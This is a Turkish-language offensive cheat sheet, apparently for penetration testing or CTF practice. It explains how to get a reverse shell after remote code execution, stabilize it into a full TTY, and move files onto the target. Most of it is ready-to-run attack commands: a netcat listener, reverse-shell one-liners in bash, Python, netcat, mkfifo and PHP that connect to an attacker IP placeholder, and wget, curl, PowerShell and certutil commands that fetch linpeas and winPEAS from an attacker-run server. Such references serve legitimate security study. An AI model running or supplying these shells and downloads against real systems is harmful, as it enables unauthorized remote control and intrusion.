# 🐚 Reverse Shell, TTY Yükseltme ve Dosya Transferi

**Amaç:** Hedef sistemde komut çalıştırma (RCE) elde edildiğinde, hedefin bizim makinemize ters bağlantı (Reverse Shell) açmasını sağlamak, gelen ilkel kabuğu tam etkileşimli terminale çevirmek ve sistemler arası dosya taşımak.

---

## 1. Dinleyici Başlatma (Saldırgan Makine)

Hedef makineden gelecek bağlantıyı yakalamak için önce kendi makinemizde bir portu dinlemeye alırız:

```bash
nc -lvnp 4444
```
*(Parametreler: `-l` dinle, `-v` detaylı çıktı, `-n` DNS çözümleme yapma, `-p` port numarası)*

---

## 2. En Sık Kullanılan Reverse Shell Tek Satırlıkları (One-Liners)

### Bash
```bash
bash -i >& /dev/tcp/<SALDIRGAN_IP>/4444 0>&1
```
*(Web URL veya form üzerinden gönderilecekse URL-Encode edilmiş hali kullanılır:)*
```bash
bash -c 'bash -i >& /dev/tcp/<SALDIRGAN_IP>/4444 0>&1'
```

### Python3
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<SALDIRGAN_IP>",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'
```

### Netcat (Eğer hedefte `-e` parametresi destekleniyorsa)
```bash
nc -e /bin/bash <SALDIRGAN_IP> 4444
```
*(Desteklemiyorsa `mkfifo` yöntemi kullanılır:)*
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <SALDIRGAN_IP> 4444 >/tmp/f
```

### PHP
```bash
php -r '$sock=fsockopen("<SALDIRGAN_IP>",4444);exec("/bin/bash -i <&3 >&3 2>&3");'
```

---

## 3. İlkel Kabuğu Tam Etkileşimli TTY'ye Çevirme (Shell Stabilization)

Netcat ile yakalanan ilk kabukta `Ctrl+C` basarsan bağlantı kopar; `su`, `sudo`, `nano` çalışmaz ve `Tab` ile otomatik tamamlama yapılmaz. Kabuğu kararlı hale getirmek için sırasıyla şu 4 adımı uygula:

```bash
# 1. Hedef kabukta Python ile pty başlat:
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. Klavyeden Ctrl + Z tuşlarına basarak oturumu arka plana at.

# 3. Kendi terminalinde ham (raw) moda geç ve oturumu öne getir:
stty raw -echo; fg

# 4. Enter'a bas ve hedef kabukta terminal tipini ayarla:
export TERM=xterm
```

---

## 4. Sistemler Arası Dosya Transferi

Yetki yükseltme araçlarını (`linpeas.sh`, `winPEAS.exe`) veya derlenmiş exploit'leri hedef makineye aktarma yöntemleri:

### Adım 1: Kendi Makinende Web Sunucusu Aç
Dosyanın bulunduğu klasörde geçici bir HTTP sunucusu başlat:
```bash
python3 -m http.server 8000
```

### Adım 2: Hedef Makineden Dosyayı Çek

**Hedef Linux ise:**
```bash
wget http://<SALDIRGAN_IP>:8000/linpeas.sh -O /tmp/linpeas.sh
# veya curl ile:
curl http://<SALDIRGAN_IP>:8000/linpeas.sh -o /tmp/linpeas.sh
```

**Hedef Windows ise:**
```powershell
# PowerShell ile indirme:
Invoke-WebRequest -Uri "http://<SALDIRGAN_IP>:8000/winPEAS.exe" -OutFile "C:\Windows\Temp\winPEAS.exe"

# CMD üzerinden Certutil ile indirme:
certutil.exe -urlcache -f http://<SALDIRGAN_IP>:8000/winPEAS.exe winPEAS.exe
```